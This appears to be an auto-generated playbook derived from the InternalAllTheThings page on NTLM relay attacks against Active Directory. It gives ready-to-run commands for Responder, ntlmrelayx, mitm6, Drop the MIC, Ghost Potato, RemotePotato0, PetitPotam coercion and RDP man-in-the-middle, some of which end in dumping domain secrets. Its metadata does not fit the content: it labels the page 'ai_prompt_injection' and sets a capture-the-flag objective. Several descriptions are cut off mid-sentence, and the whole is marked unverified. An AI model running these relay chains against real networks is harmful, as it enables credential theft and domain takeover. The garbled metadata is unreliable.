# Internal - NTLM Relay

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-60B170FF60A62BAF`
> Repository: swisskyrepo/InternalAllTheThings
> Original path: docs/active-directory/internal-relay-ntlm.md
> Source: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-relay-ntlm.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `ai_prompt_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

NTLM reflection vulnerability in the SMB protocolOnly targeting Windows 2000 to Windows Server 2008. This vulnerability allows an attacker to redirect an incoming SMB connection back to the machine it came from and then access the victim machine using the victim’s own credentials.

## Concept

NTLM reflection vulnerability in the SMB protocolOnly targeting Windows 2000 to Windows Server 2008. This vulnerability allows an attacker to redirect an incoming SMB connection back to the machine it came from and then access the victim machine using the victim’s own credentials.

## Objective

Reproduce the documented solution for Internal - NTLM Relay and recover the flag.

## Prerequisites

- Install: pip install .

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- MS08-068 NTLM reflection
- LDAP signing not required and LDAP channel binding disabled
- SMB Signing Disabled and IPv6
- Drop the MIC - CVE-2019-1040

## Tools

netcat, socat, python, file, hashcat, git, smbclient, crackmapexec, impacket, responder

## Phases

### analysis: MS08-068 NTLM reflection

NTLM reflection vulnerability in the SMB protocolOnly targeting Windows 2000 to Windows Server 2008. This vulnerability allows an attacker to redirect an incoming SMB connection back to the machine it came from and then access the victim machine using the victim’s own credentials.

```bash
msf > use exploit/windows/smb/smb_relay
msf exploit(smb_relay) > show targets
```

### analysis: LDAP signing not required and LDAP channel binding disabled

During security assessment, sometimes we don't have any account to perform the audit. Therefore we can inject ourselves into the Active Directory by performing NTLM relaying attack. For this technique three requirements are needed: LDAP signing not required (by default set to Not required) LDAP channel binding is disabled. (by default disabled) ms-DS-MachineAccountQuota needs to be at least at 1 for the account relayed (10 by default) Then we can use a tool to poison LLMNR, MDNS and NETBIOS requ

```bash
# On first terminal
sudo ./Responder.py -I eth0 -wfrd -P -v

# On second terminal
sudo python ./ntlmrelayx.py -t ldaps://IP_DC --add-computer
```

### analysis: SMB Signing Disabled and IPv6

Since MS16-077 the location of the WPAD file is no longer requested via broadcast protocols, but only via DNS.

```bash
netexec smb $hosts --gen-relay-list relay.txt

# DNS takeover via IPv6, mitm6 will request an IPv6 address via DHCPv6
# -d is the domain name that we filter our request on - the attacked domain
# -i is the interface we have mitm6 listen on for events
mitm6 -i eth0 -d $domain

# spoofing WPAD and relaying NTLM credentials
impacket-ntlmrelayx -6 -wh $attacker_ip -of loot -tf relay.txt
impacket-ntlmrelayx -6 -wh $attacker_ip -l /tmp -socks -debug

# -ip is the interface you want the relay to run on
# -wh is for WPAD host, specifying your wpad file to serve
# -t is the target where you want to relay to.
impacket-ntlmrelayx -ip {target_ip} -wh $attacker_ip -t ldaps://{target_ip}
```

### analysis: Drop the MIC - CVE-2019-1040

The CVE-2019-1040 vulnerability makes it possible to modify the NTLM authentication packets without invalidating the authentication, and thus enabling an attacker to remove the flags which would prevent relaying from SMB to LDAP Check vulnerability with cve-2019-1040-scanner Using any AD account, connect over SMB to a victim Exchange server, and trigger the SpoolService bug. The attacker server will connect back to you over SMB, which can be relayed with a modified version of ntlmrelayx to LDAP.

**Expected:** python2 scanMIC.py 'DOMAIN/USERNAME:PASSWORD@TARGET'
[*] CVE-2019-1040 scanner by @_dirkjan / Fox-IT - Based on impacket by SecureAuth
[*] Target TARGET is not vulnerable to CVE-2019-1040 (authentication was rejected)

### analysis: Drop the MIC 2 - CVE-2019-1166

A tampering vulnerability exists in Microsoft Windows when a man-in-the-middle attacker is able to successfully bypass the NTLM MIC (Message Integrity Check) protection. An attacker who successfully exploited this vulnerability could gain the ability to downgrade NTLM security features. To exploit this vulnerability, the attacker would need to tamper with the NTLM exchange. The attacker could then modify flags of the NTLM packet without invalidating the signature. Unset the signing flags in the

```bash
ntlmrelayx.py -t ldap://dc.domain.com --escalate-user 'youruser$' -smb2support --remove-mic --delegate-access
```

### analysis: Ghost Potato - CVE-2019-1384

Requirements: User must be a member of the local Administrators group User must be a member of the Backup Operators group Token must be elevated Using a modified version of ntlmrelayx :

```bash
ntlmrelayx -smb2support --no-smb-server --gpotato-startup rat.exe
```

### analysis: RemotePotato0 DCOM DCE RPC relay

It abuses the DCOM activation service and trigger an NTLM authentication of the user currently logged on in the target machine Requirements: a shell in session 0 (e.g. WinRm shell or SSH shell) a privileged user is logged on in the session 1 (e.g. a Domain Admin user)

```bash
# https://github.com/antonioCoco/RemotePotato0/
Terminal> sudo socat TCP-LISTEN:135,fork,reuseaddr TCP:{target_ip}:9998 & # Can be omitted for Windows Server  sudo ntlmrelayx.py -t ldap://{target_ip} --no-wcf-server --escalate-user winrm_user_1
Session0> RemotePotato0.exe -r {target_ip} -p 9998 -s 2
Terminal> psexec.py 'LAB/winrm_user_1:Password123!@{target_ip}'
```

### analysis: DNS Poisonning - Relay delegation with mitm6

Requirements: IPv6 enabled (Windows prefers IPV6 over IPv4) LDAP over TLS (LDAPS) ntlmrelayx relays the captured credentials to LDAP on the domain controller, uses that to create a new machine account, print the account's name and password and modifies the delegation rights of it.

```bash
git clone https://github.com/fox-it/mitm6.git
cd /opt/tools/mitm6
pip install .

mitm6 -hw ws02 -d lab.local --ignore-nofqnd
# -d: the domain name that we filter our request on (the attacked domain)
# -i: the interface we have mitm6 listen on for events
# -hw: host whitelist

ntlmrelayx.py -ip {target_ip} -t ldaps://dc01.lab.local -wh attacker-wpad
ntlmrelayx.py -ip {target_ip} -t ldaps://dc01.lab.local -wh attacker-wpad --add-computer
# -ip: the interface you want the relay to run on
# -wh: WPAD host, specifying your wpad file to serve
# -t: the target where you want to relay to

# now granting delegation rights and then do a RBCD
ntlmrelayx.py -t ldaps://dc01.lab.local --delegate-access --no-smb-server -wh attacker-wpad
getST.py -spn cifs/target.lab.local lab.local/GENERATED\$ -impersonate Administrator
export KRB5CCNAME=administrator.ccache
secretsdump.py -k -no-pass target.lab.local
```

### analysis: Relaying with WebDav Trick

Example of exploitation where you can coerce machine accounts to authenticate to a host and combine it with Resource Based Constrained Delegation to gain elevated access. It allows attackers to elicit authentications made over HTTP instead of SMB Requirement: WebClient service Exploitation: Discover machines on the network with enabled WebClient service webclientservicescanner 'domain.local'/'user':'password'@'machine' netexec smb {target_ip} -d 'domain' -u 'user' -p 'password' -M webdav GetWebD

```bash
python3 /opt/krbrelayx/dnstool.py -u lab.lan\\jdoe -p 'P@ssw0rd' -r attacker.lab.lan -a add -d {target_ip} {target_ip}
python3 /opt/PetitPotam.py -u jdoe -p 'P@ssw0rd' -d lab.lan attacker@80/test {target_ip}
```

### analysis: Man-in-the-middle RDP connections with pyrdp-mitm

GoSecure/pyrdp RDP Man-in-the-Middle – Smile! You’re on Camera Usage Exploitation If Network Level Authentication (NLA) is enabled, you will obtain the client's NetNTLMv2 challenge If NLA is disabled, you will obtain the password in plaintext Other features are available such as keystroke recording Alternatives SySS-Research/Seth, performs ARP spoofing prior to launching the RDP listener

```bash
pyrdp-mitm.py 
pyrdp-mitp.py : # with custom port
pyrdp-mitm.py  -k private_key.pem -c certificate.pem # with custom key and certificate
```

## Source

- Repository: `swisskyrepo/InternalAllTheThings`
- Path: `docs/active-directory/internal-relay-ntlm.md`
- Commit: `203bb0c0b290bf7c9158c32d43523b8d66f292c1`
- URL: https://github.com/swisskyrepo/InternalAllTheThings/blob/203bb0c0b290bf7c9158c32d43523b8d66f292c1/docs/active-directory/internal-relay-ntlm.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
